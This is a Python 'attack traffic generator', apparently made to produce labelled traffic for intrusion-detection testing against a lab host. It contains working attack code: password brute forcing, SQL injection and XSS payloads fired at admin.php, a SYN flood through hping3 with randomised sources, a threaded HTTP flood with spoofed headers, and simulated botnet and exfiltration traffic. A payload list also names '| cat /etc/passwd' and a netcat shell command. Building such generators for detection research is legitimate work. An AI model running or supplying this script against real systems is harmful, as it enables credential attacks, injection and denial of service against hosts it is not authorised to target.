#!/usr/bin/env python3
"""
Comprehensive Attack Traffic Generator
Generates realistic attack patterns for all 6 threat types
"""

import requests
import time
import subprocess
import random
import string
from concurrent.futures import ThreadPoolExecutor
import os

class AttackGenerator:
    def __init__(self, target_ip="192.168.88.69", target_port=8080):
        self.target = f"http://{target_ip}:{target_port}"
        self.target_ip = target_ip
        self.target_port = target_port
        
    def log(self, attack_type, message):
        timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
        print(f"[{timestamp}] [{attack_type}] {message}")
    
    # ============= 1. BRUTEFORCE ATTACK =============
    def bruteforce_attack(self, duration=30):
        """SSH/FTP Brute Force - Multiple failed login attempts"""
        self.log("BRUTEFORCE", f"Starting brute force attack for {duration}s")
        
        passwords = ['admin', 'password', '123456', 'admin123', 'root', 'test', 
                    'password123', '12345678', 'qwerty', 'abc123']
        usernames = ['admin', 'root', 'user', 'test', 'administrator']
        
        end_time = time.time() + duration
        attempts = 0
        
        while time.time() < end_time:
            username = random.choice(usernames)
            password = random.choice(passwords)
            
            try:
                resp = requests.post(
                    f"{self.target}/login.php",
                    data={'username': username, 'password': password},
                    timeout=2
                )
                attempts += 1
                time.sleep(0.1)  # 10 attempts/second
            except Exception as e:
                self.log("BRUTEFORCE", f"Error: {e}")
                time.sleep(1)
        
        self.log("BRUTEFORCE", f"Completed {attempts} login attempts")
    
    # ============= 2. WEBATTACK =============
    def webattack(self, duration=30):
        """SQL Injection, XSS, Command Injection attacks"""
        self.log("WEBATTACK", f"Starting web attacks for {duration}s")
        
        sql_payloads = [
            "1' OR '1'='1",
            "1; DROP TABLE users",
            "1' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1--",
            "1' AND 1=0 UNION ALL SELECT 'admin', 'password'",
        ]
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
        ]
        
        cmd_payloads = [
            "; ls -la",
            "| cat /etc/passwd",
            "&& whoami",
            "; nc -e /bin/sh",
        ]
        
        end_time = time.time() + duration
        attacks = 0
        
        while time.time() < end_time:
            # SQL Injection
            try:
                payload = random.choice(sql_payloads)
                requests.get(f"{self.target}/admin.php?id={payload}", timeout=2)
                attacks += 1
            except:
                pass
            
            # XSS
            try:
                payload = random.choice(xss_payloads)
                requests.get(f"{self.target}/admin.php?search={payload}", timeout=2)
                attacks += 1
            except:
                pass
            
            time.sleep(0.2)
        
        self.log("WEBATTACK", f"Completed {attacks} web attack attempts")
    
    # ============= 3. DoS ATTACK =============
    def dos_attack(self, duration=30):
        """SYN Flood / ICMP Flood using hping3"""
        self.log("DoS", f"Starting DoS attack for {duration}s")
        
        try:
            # SYN flood
            cmd = f"timeout {duration} hping3 -S -p {self.target_port} --flood --rand-source {self.target_ip}"
            subprocess.run(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.log("DoS", "SYN flood completed")
        except Exception as e:
            # Fallback to HTTP flood if hping3 not available
            self.log("DoS", "hping3 not available, using HTTP flood")
            end_time = time.time() + duration
            while time.time() < end_time:
                try:
                    for _ in range(50):
                        requests.get(self.target, timeout=0.5)
                except:
                    pass
    
    # ============= 4. DDoS ATTACK =============
    def ddos_attack(self, duration=30):
        """Distributed attack simulation - High volume from multiple sources"""
        self.log("DDoS", f"Starting DDoS attack for {duration}s")
        
        def flood_worker():
            end_time = time.time() + duration
            while time.time() < end_time:
                try:
                    # Rapid requests with random user agents
                    headers = {
                        'User-Agent': f'Bot-{random.randint(1000,9999)}',
                        'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                    }
                    for _ in range(10):
                        requests.get(self.target, headers=headers, timeout=0.5)
                except:
                    pass
        
        # Simulate distributed sources
        with ThreadPoolExecutor(max_workers=20) as executor:
            for _ in range(20):
                executor.submit(flood_worker)
        
        self.log("DDoS", "DDoS attack completed")
    
    # ============= 5. BOTNET ATTACK =============
    def botnet_attack(self, duration=30):
        """Botnet C&C communication simulation"""
        self.log("BOTNET", f"Starting botnet C&C simulation for {duration}s")
        
        # Simulate bot check-in, command fetch, data exfiltration
        end_time = time.time() + duration
        
        while time.time() < end_time:
            try:
                # Bot check-in
                bot_id = ''.join(random.choices(string.hexdigits, k=16))
                requests.post(
                    f"{self.target}/api.php",
                    data={'bot_id': bot_id, 'status': 'active'},
                    timeout=2
                )
                
                # Command fetch
                requests.get(
                    f"{self.target}/admin.php?cmd=fetch&bot={bot_id}",
                    timeout=2
                )
                
                # Simulated encrypted traffic
                encrypted_data = ''.join(random.choices(string.ascii_letters + string.digits, k=256))
                requests.post(
                    f"{self.target}/upload.php",
                    data={'data': encrypted_data},
                    timeout=2
                )
                
                time.sleep(1)
            except:
                pass
        
        self.log("BOTNET", "Botnet simulation completed")
    
    # ============= 6. INFILTRATION ATTACK =============
    def infiltration_attack(self, duration=30):
        """Data exfiltration - Large data transfers"""
        self.log("INFILTRATION", f"Starting data exfiltration for {duration}s")
        
        end_time = time.time() + duration
        total_bytes = 0
        
        while time.time() < end_time:
            try:
                # Simulate stealing large files
                large_data = ''.join(random.choices(string.ascii_letters, k=1024*100))  # 100KB
                resp = requests.post(
                    f"{self.target}/upload.php",
                    files={'file': ('stolen_data.txt', large_data)},
                    timeout=5
                )
                total_bytes += len(large_data)
                time.sleep(2)
            except Exception as e:
                self.log("INFILTRATION", f"Error: {e}")
                time.sleep(1)
        
        self.log("INFILTRATION", f"Exfiltrated {total_bytes/1024/1024:.2f} MB")
    
    # ============= SEQUENTIAL EXECUTION =============
    def run_all_attacks(self, duration_each=30):
        """Run all attack types sequentially"""
        attacks = [
            ("BRUTEFORCE", self.bruteforce_attack),
            ("WEBATTACK", self.webattack),
            ("DoS", self.dos_attack),
            ("DDoS", self.ddos_attack),
            ("BOTNET", self.botnet_attack),
            ("INFILTRATION", self.infiltration_attack),
        ]
        
        print("=" * 60)
        print("COMPREHENSIVE ATTACK SIMULATION")
        print(f"Target: {self.target}")
        print(f"Duration per attack: {duration_each}s")
        print("=" * 60)
        
        for attack_name, attack_func in attacks:
            print(f"\n{'='*60}")
            attack_func(duration=duration_each)
            print(f"Waiting 10s before next attack...\n")
            time.sleep(10)  # Gap between attacks for clear separation
        
        print("\n" + "=" * 60)
        print("ALL ATTACKS COMPLETED")
        print("=" * 60)


if __name__ == "__main__":
    import sys
    
    target_ip = sys.argv[1] if len(sys.argv) > 1 else "192.168.88.69"
    target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 8080
    duration = int(sys.argv[3]) if len(sys.argv) > 3 else 30
    
    generator = AttackGenerator(target_ip, target_port)
    
    print(f"""
╔══════════════════════════════════════════════════════════╗
║     ATTACK TRAFFIC GENERATOR - SECURITY TESTING          ║
╚══════════════════════════════════════════════════════════╝

Target: {target_ip}:{target_port}
Duration per attack: {duration}s

Attack types to execute:
1. Bruteforce (SSH/FTP login attempts)
2. WebAttack (SQL Injection, XSS)
3. DoS (SYN/ICMP Flood)
4. DDoS (Distributed flood)
5. Botnet (C&C communication)
6. Infiltration (Data exfiltration)

Starting in 3 seconds...
    """)
    
    time.sleep(3)
    generator.run_all_attacks(duration_each=duration)
